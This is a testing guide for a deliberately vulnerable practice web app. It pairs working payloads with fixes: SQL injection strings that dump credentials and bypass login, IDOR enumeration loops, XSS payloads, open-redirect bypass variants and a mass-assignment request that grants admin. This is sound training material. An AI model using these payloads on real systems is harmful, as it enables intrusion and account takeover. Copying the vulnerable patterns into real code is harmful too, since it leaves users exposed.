# VulnLab testing guide

Set `B` to your base URL (`http://localhost:8787` locally, or your `*.workers.dev` hostname):

```bash
B=http://localhost:8787
```

Seeded users (password in plaintext, which is itself a finding):

| id | email | role | password |
|----|-------|------|----------|
| 1 | alice@vulnlab.test | admin | AdminPass!1 |
| 2 | bob@vulnlab.test | member | bobpass |
| 3 | carol@vulnlab.test | member | carolpass |
| 4 | dave@vulnlab.test | member | davepass |

---

## 1. SQL injection (string concatenation), `/directory?name=` and `/login`

**Cause:** `"... WHERE name LIKE '%" + q + "%'"` in `directory()`. The page prints the executed SQL and raw DB errors.

**Detect**
1. `name=alice` returns one row. Then try `name='`. A `SQL error: unrecognized token` confirms the quote breaks the query.
2. `name=zzz' OR '1'='1` returns every user (boolean-based).

**Exploit**
- Column count: `zzz' ORDER BY 4--` works, `ORDER BY 5--` errors, so the query has 4 columns.
- Dump credentials:
  ```bash
  curl -sG $B/directory --data-urlencode "name=zzz' UNION SELECT id,email,password,phone FROM users--"
  ```
- Schema: `zzz' UNION SELECT 1,name,sql,4 FROM sqlite_master--`

### Login form (auth bypass)
`login()` builds `WHERE email='<email>' AND password='<password>'` by concatenation.
- Bypass: email `' OR 1=1--`, any password. You are logged in as the first row (Alice, admin), so `/admin` returns 200.
- Targeted: email `bob@vulnlab.test'--` logs in as Bob without his password.
- Error-based: email `'` shows `SQL error: ... unrecognized token`.
```bash
curl -si --data-urlencode "email=' OR 1=1--" -d 'password=x' $B/login | grep -i '^location'
```

**Fix:** parameterized queries: `.prepare("... LIKE ?").bind(f"%{q}%")`.

---

## 2. IDOR, `/profile?id=` and `/api/profile?id=`

**Cause:** the id comes from the query string and is never compared to the session user.

**Detect / exploit**
1. Log in as bob (id 2) and open `/profile`. Change the URL to `?id=1`: you see Alice's admin profile and password.
2. Without logging in at all:
   ```bash
   for i in 1 2 3 4 5; do curl -s "$B/api/profile?id=$i"; echo; done
   ```
   Sequential ids make enumeration trivial. A 404 marks the end of the range.

**Fix:** ignore the id parameter (use `session["user"]["id"]`), or authorize `id == session id or role == admin`. Use unguessable ids as defense in depth, not as the control.

---

## 3. Reflected XSS, `/search?q=`

**Cause:** `{{ q|safe }}` disables Jinja autoescaping.

**Detect:** `/search?q=<b>x</b>` renders bold text, so HTML is not escaped.

**Exploit**
- `/search?q=<img src=x onerror=alert(document.domain)>`
- `/search?q=<script>alert(1)</script>`
- Cookie access is limited because Flask's session cookie is `HttpOnly` by default. Demonstrate impact with a forged action or DOM rewrite instead.

```bash
curl -sG $B/search --data-urlencode 'q=<script>alert(1)</script>' | grep script
```

**Fix:** remove `|safe`, and add a CSP.

---

## 4. Open redirect, `/redirect?url=` and `/login?next=`

**Cause:** both pass user input to `redirect()` with no allowlist.

**Detect**
```bash
curl -si "$B/redirect?url=https://evil.example" | grep -i '^location'
curl -si -d 'email=bob@vulnlab.test&password=bobpass&next=https://evil.example' $B/login | grep -i '^location'
```
Both return `302` with `Location: https://evil.example`.

**Exploit:** send a victim `/login?next=https://evil.example/fake-login`. After they log in on the trusted domain, they land on the attacker's page. Also try bypasses if you add a filter: `//evil.example`, `https:evil.example`, `/\evil.example`, `https://trusted.com@evil.example`.

**Fix:** allow only relative paths (`next.startswith("/") and not next.startswith("//")`) or an explicit host allowlist.

---

## 5. Mass assignment, `POST /signup`

**Cause:** `signup()` copies every body key that matches a model field (`name, email, phone, role, password`) into the INSERT. The HTML form only sends four fields and the server defaults `role` to `member`, but a client-supplied `role` is trusted.

**Detect:** normal signup, then check the returned object:
```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"name":"Eve","email":"eve@x.test","phone":"1","password":"p"}' $B/signup
# -> "role":"member"
```

**Exploit:** add the extra field.
```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"name":"Mallory","email":"m@x.test","phone":"1","password":"p","role":"admin"}' $B/signup
# -> "role":"admin"
```
Log in as `m@x.test` / `p` and open `/admin`: `200` with the full user table (a normal member gets `403`). You can also tamper with the form in browser dev tools or Burp by adding `role=admin` to the POST body.

**Fix:** allowlist writable fields (`name, email, phone, password`) and set `role` on the server.

---

## Bonus findings
- Plaintext passwords stored and shown on profiles.
- Hardcoded weak `secret_key`, so Flask sessions can be forged (`flask-unsign`).
- No CSRF protection, no rate limiting, verbose SQL errors.

## Reset
Data lives in Cloudflare D1. Schema and seed users are in `migrations/`. To reset the local DB:
```bash
rm -rf .wrangler/state && npx wrangler d1 migrations apply vulnlab --local
```
For a deployed DB, delete the extra rows with `npx wrangler d1 execute vulnlab --remote --command "DELETE FROM users WHERE id > 4"`.
